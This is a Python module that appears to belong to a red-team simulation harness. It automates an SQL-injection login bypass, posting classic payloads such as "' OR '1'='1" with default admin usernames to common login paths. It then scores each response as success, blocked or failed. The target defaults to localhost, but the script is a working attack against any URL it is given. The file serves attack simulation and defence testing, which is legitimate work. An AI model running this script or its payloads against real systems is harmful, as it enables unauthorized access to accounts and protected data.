from __future__ import annotations

import json
import os
import uuid
from pathlib import Path
from typing import Any, Callable

import requests

DEFAULT_PROFILE_PATH = Path(__file__).resolve().parent / "assets" / "pentagi_base_web_pentest.md"
DEFAULT_LOGIN_PATHS = ("/login", "/api/login", "/auth/login")
DEFAULT_USERNAMES = ("admin", "administrator", "test")
DEFAULT_SQLI_PAYLOADS = (
    "' OR '1'='1",
    "' OR 1=1 --",
    '" OR "1"="1',
)
DEFAULT_TIMEOUT_SEC = 5
BLOCKED_STATUS_CODES = {403, 429}

RedEventLogger = Callable[[str], None]


def _split_csv(value: str | None, fallback: tuple[str, ...]) -> tuple[str, ...]:
    if not value or not value.strip():
        return fallback
    cleaned = tuple(item.strip() for item in value.split(",") if item.strip())
    return cleaned or fallback


def _normalize_path(path: str) -> str:
    raw = path.strip()
    if not raw:
        return "/login"
    if not raw.startswith("/"):
        return "/" + raw
    return raw


def _extract_sqli_evidence(response_text: str) -> dict[str, Any]:
    if not response_text:
        return {
            "sqli_bypass": False,
            "protected_records_accessed": False,
            "protected_records": None,
            "records_count": None,
        }
    try:
        payload = json.loads(response_text)
    except Exception:
        return {
            "sqli_bypass": False,
            "protected_records_accessed": False,
            "protected_records": None,
            "records_count": None,
        }
    if not isinstance(payload, dict):
        return {
            "sqli_bypass": False,
            "protected_records_accessed": False,
            "protected_records": None,
            "records_count": None,
        }
    protected_records = payload.get("protected_records")
    protected_access = bool(payload.get("protected_records_accessed"))
    if not protected_access and isinstance(protected_records, str):
        protected_access = protected_records.lower() == "accessible"
    return {
        "sqli_bypass": bool(payload.get("sqli_bypass")),
        "protected_records_accessed": protected_access,
        "protected_records": protected_records,
        "records_count": payload.get("records_count"),
    }


def _load_profile() -> dict[str, Any]:
    profile_path = Path(os.getenv("RED_PENTAGI_PROMPT_PATH", str(DEFAULT_PROFILE_PATH)))
    if not profile_path.exists():
        return {
            "prompt_loaded": False,
            "profile_name": "pentagi_base_web_pentest",
            "profile_path": str(profile_path),
            "checklist_items": 0,
        }

    try:
        text = profile_path.read_text(encoding="utf-8")
    except Exception:
        return {
            "prompt_loaded": False,
            "profile_name": "pentagi_base_web_pentest",
            "profile_path": str(profile_path),
            "checklist_items": 0,
        }

    checklist_items = 0
    for line in text.splitlines():
        stripped = line.strip()
        if stripped.startswith("- ") or stripped.startswith("* "):
            checklist_items += 1

    return {
        "prompt_loaded": True,
        "profile_name": "pentagi_base_web_pentest",
        "profile_path": str(profile_path),
        "checklist_items": checklist_items,
    }


def _classify(
    status_code: int | None,
    error: str,
    *,
    sqli_bypass: bool = False,
    protected_records_accessed: bool = False,
) -> tuple[str, bool | None]:
    if status_code is None:
        return ("ERROR" if error else "UNKNOWN"), None
    if status_code in BLOCKED_STATUS_CODES:
        return "BLOCKED", True
    if 200 <= status_code < 300:
        if sqli_bypass or protected_records_accessed:
            return "SUCCESS", False
        return "FAILED", None
    if status_code in {400, 401, 404}:
        return "FAILED", None
    return "ERROR", None


def _summarize_attempts(attempts: list[dict[str, Any]]) -> dict[str, Any]:
    if not attempts:
        return {
            "request_id": "",
            "status_code": None,
            "response": "",
            "error": "no_attempts",
            "result": "ERROR",
            "attack_blocked": None,
            "attempts_total": 0,
            "blocked_attempts": 0,
            "error_attempts": 0,
            "successful_attempts": 0,
        }

    representative = attempts[-1]
    for attempt in attempts:
        if (
            str(attempt.get("result") or "").upper() == "SUCCESS"
            or attempt.get("sqli_bypass")
            or attempt.get("protected_records_accessed")
        ):
            representative = attempt
            break
    else:
        for attempt in attempts:
            if attempt.get("attack_blocked") is True and attempt.get("status_code") in {400, 401, 403, 429}:
                representative = attempt
                break
        else:
            for attempt in attempts:
                if attempt.get("attack_blocked") is True:
                    representative = attempt
                    break

    blocked_attempts = sum(1 for item in attempts if item.get("attack_blocked") is True)
    error_attempts = sum(1 for item in attempts if item.get("status_code") is None)
    successful_attempts = sum(
        1
        for item in attempts
        if str(item.get("result") or "").upper() == "SUCCESS"
        or item.get("sqli_bypass")
        or item.get("protected_records_accessed")
    )

    if successful_attempts > 0:
        overall_result = "SUCCESS"
        overall_blocked: bool | None = False
    elif blocked_attempts > 0 and blocked_attempts + error_attempts == len(attempts):
        overall_result = "BLOCKED"
        overall_blocked = True
    else:
        overall_result = "ERROR"
        overall_blocked = None

    return {
        "request_id": representative.get("request_id"),
        "status_code": representative.get("status_code"),
        "response": representative.get("response", ""),
        "error": representative.get("error", ""),
        "result": overall_result,
        "attack_blocked": overall_blocked,
        "attempts_total": len(attempts),
        "blocked_attempts": blocked_attempts,
        "error_attempts": error_attempts,
        "successful_attempts": successful_attempts,
    }


def run_pentagi_sqli_strategy(
    *,
    base_url: str,
    log_red_event: Callable[..., None],
) -> dict[str, Any]:
    base = (base_url or "http://127.0.0.1:5000").rstrip("/")
    login_paths = tuple(_normalize_path(path) for path in _split_csv(os.getenv("RED_PENTAGI_LOGIN_PATHS"), DEFAULT_LOGIN_PATHS))
    usernames = _split_csv(os.getenv("RED_PENTAGI_USERNAMES"), DEFAULT_USERNAMES)
    payloads = _split_csv(os.getenv("RED_PENTAGI_SQLI_PAYLOADS"), DEFAULT_SQLI_PAYLOADS)
    timeout_sec = max(1, int(os.getenv("RED_PENTAGI_TIMEOUT_SEC", str(DEFAULT_TIMEOUT_SEC))))
    session_id = str(os.getenv("RED_SESSION_ID") or f"red-sqli-{os.getenv('RUN_ID', 'manual')}").strip()

    profile = _load_profile()
    log_red_event(
        "RED_PROFILE_LOADED",
        provider="pentagi",
        attack="SQLI_LOGIN_BYPASS",
        profile_name=profile.get("profile_name"),
        profile_path=profile.get("profile_path"),
        prompt_loaded=profile.get("prompt_loaded"),
        checklist_items=profile.get("checklist_items"),
        login_paths=list(login_paths),
        username_candidates=list(usernames),
        payload_candidates=len(payloads),
    )

    attempts: list[dict[str, Any]] = []

    for login_path in login_paths:
        target_url = f"{base}{login_path}"
        for username in usernames:
            for password_payload in payloads:
                request_id = uuid.uuid4().hex
                log_red_event(
                    "RED_ATTACK_ATTEMPT",
                    request_id=request_id,
                    ip="127.0.0.1",
                    username=username,
                    target=target_url,
                    attack="SQLI_LOGIN_BYPASS",
                    provider="pentagi",
                    payload_signature="pentagi_sqli_variants",
                    login_path=login_path,
                    result="ATTEMPT",
                )

                try:
                    response = requests.post(
                        target_url,
                        data={"username": username, "password": password_payload},
                        headers={"X-Request-ID": request_id, "X-Session-Id": session_id},
                        timeout=timeout_sec,
                    )
                    status_code = response.status_code
                    response_text = response.text
                    error = ""
                except requests.RequestException as exc:
                    status_code = None
                    response_text = ""
                    error = str(exc)

                evidence = _extract_sqli_evidence(response_text or "")
                result, attack_blocked = _classify(
                    status_code,
                    error,
                    sqli_bypass=bool(evidence.get("sqli_bypass")),
                    protected_records_accessed=bool(evidence.get("protected_records_accessed")),
                )
                attempt = {
                    "request_id": request_id,
                    "status_code": status_code,
                    "response": response_text,
                    "error": error,
                    "result": result,
                    "attack_blocked": attack_blocked,
                    "sqli_bypass": evidence.get("sqli_bypass"),
                    "protected_records_accessed": evidence.get("protected_records_accessed"),
                    "protected_records": evidence.get("protected_records"),
                    "records_count": evidence.get("records_count"),
                    "provider": "pentagi",
                    "target": target_url,
                    "login_path": login_path,
                    "username": username,
                }
                attempts.append(attempt)
                log_red_event("RED_ATTACK_RESULT", **attempt)

                if attack_blocked is False and status_code is not None and 200 <= status_code < 300:
                    summary = _summarize_attempts(attempts)
                    summary.update(
                        {
                            "provider": "pentagi",
                            "strategy": "base_web_pentest_sqli_focus",
                            "profile_name": profile.get("profile_name"),
                            "profile_path": profile.get("profile_path"),
                            "prompt_loaded": profile.get("prompt_loaded"),
                        }
                    )
                    return summary

    summary = _summarize_attempts(attempts)
    summary.update(
        {
            "provider": "pentagi",
            "strategy": "base_web_pentest_sqli_focus",
            "profile_name": profile.get("profile_name"),
            "profile_path": profile.get("profile_path"),
            "prompt_loaded": profile.get("prompt_loaded"),
        }
    )
    return summary
